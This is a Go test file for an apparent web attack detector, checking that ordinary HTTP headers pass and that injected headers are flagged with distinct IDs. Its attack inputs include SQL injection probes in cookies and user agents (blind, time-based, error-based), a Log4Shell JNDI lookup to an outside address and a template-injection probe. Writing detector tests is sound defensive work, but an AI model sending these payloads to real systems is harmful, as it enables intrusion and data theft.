package scoring

import (
	"net/http"
	"testing"
)

func TestHeaderTricks(t *testing.T) {
	for name, values := range map[string][]string{
		"User-Agent": {
			"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
			"Mozilla/5.0 (iPhone; CPU iPhone OS 26_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.1 Mobile/15E148 Safari/604.1",
			"Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", "curl/8.19.0", "python-requests/2.34 (linux)",
		},
		"Cookie": {
			"PHPSESSID=9b0l7tq0b8c6; _ga=GA1.2.1034567890.1798272008; _gid=GA1.2.99.1798272008",
			"_shop_session=BAh7CEkiD3Nlc3Npb25faWQGOgZFVEki--5a1b2c3d4e5f60718293a4b5c6d7e8f901234567",
			"OptanonConsent=isGpcEnabled=0&datestamp=Sun+Dec+27+2026+01%3A15%3A04+GMT%2B1100+(Australian+Eastern+Daylight+Time)&version=202410.1.0",
			"OptanonConsent=datestamp=Sun%20Dec%2027%202026%2001%3A15%3A04%20GMT%2B1100%20%28Australian%20Eastern%20Daylight%20Time%29",
			`prefs={"theme":"dark","cups":[1,2,3]}; tz=Australia%2FSydney`,
		},
		"Referer":             {"https://shop.example/search?q=max(price)'"},
		"Content-Disposition": {`form-data; filename="Bob's cups.jpg"`, "attachment; filename*=UTF-8''cups.jpg"},
		"Baggage":             {"sentry-transaction=Cups.list(),sentry-sample_rate=0.1"},
		"Accept-Language":     {"en-AU,en;q=0.9"},
		"If-None-Match":       {`W/"5f-18c2a"`},
		"X-Requested-With":    {"XMLHttpRequest"},
		"Authorization":       {"Bearer it's.a(token)"},
	} {
		for _, v := range values {
			if HeaderTricks(http.Header{name: {v}}) != 0 {
				t.Errorf("%s: %s is a trick", name, v)
			}
		}
	}
	tricks := map[uint64]string{}
	for _, c := range [][2]string{
		{"Cookie", "lang=en; id=1' and ascii(pw)>64-- -"}, {"Cookie", "lang=en; id=1' and ascii(pw)>96-- -"}, {"Cookie", "id=1%27%20and%20ascii%28pw%29%3E64"},
		{"Cookie", "id=if(ascii(substring(pw,1,1))>64,1,exp(710))"}, {"Cookie", "id=1%20and%20sleep%285%29"},
		{"User-Agent", "Mozilla/5.0' and sleep(5)#"}, {"X-Forwarded-For", "1' or 1=1"}, {"X-Api-Version", "${jndi:ldap://203.0.113.7/a}"}, {"X-Name", "{{7*7}}"},
	} {
		n := HeaderTricks(http.Header{c[0]: {c[1]}})
		if n == 0 || tricks[n] != "" {
			t.Errorf("%s: %s: %x, as %q", c[0], c[1], n, tricks[n])
		}
		tricks[n] = c[1]
	}
	// What else is in the cookies does not matter, nor how often this is asked.
	header := func(session string) http.Header {
		return http.Header{"Cookie": {"session=" + session + "; id=1' or 1=1", "a=b"}, "X-A": {"it's"}, "X-B": {"now()"}, "Accept": {"*/*"}}
	}
	for range 20 {
		if a, b := HeaderTricks(header("one")), HeaderTricks(header("two")); a == 0 || a != b {
			t.Fatalf("%x and %x", a, b)
		}
	}
	// Setting the text again, as for a body that comes later, changes nothing.
	ev := &Event{Method: "GET"}
	ev.SetHeaders(header("one"))
	ev.SetText("/items", "q=cups", nil)
	first := ev.PayloadID()
	if ev.SetText("/items", "q=cups", nil); ev.PayloadID() != first {
		t.Error("the second time it is another payload")
	}
}
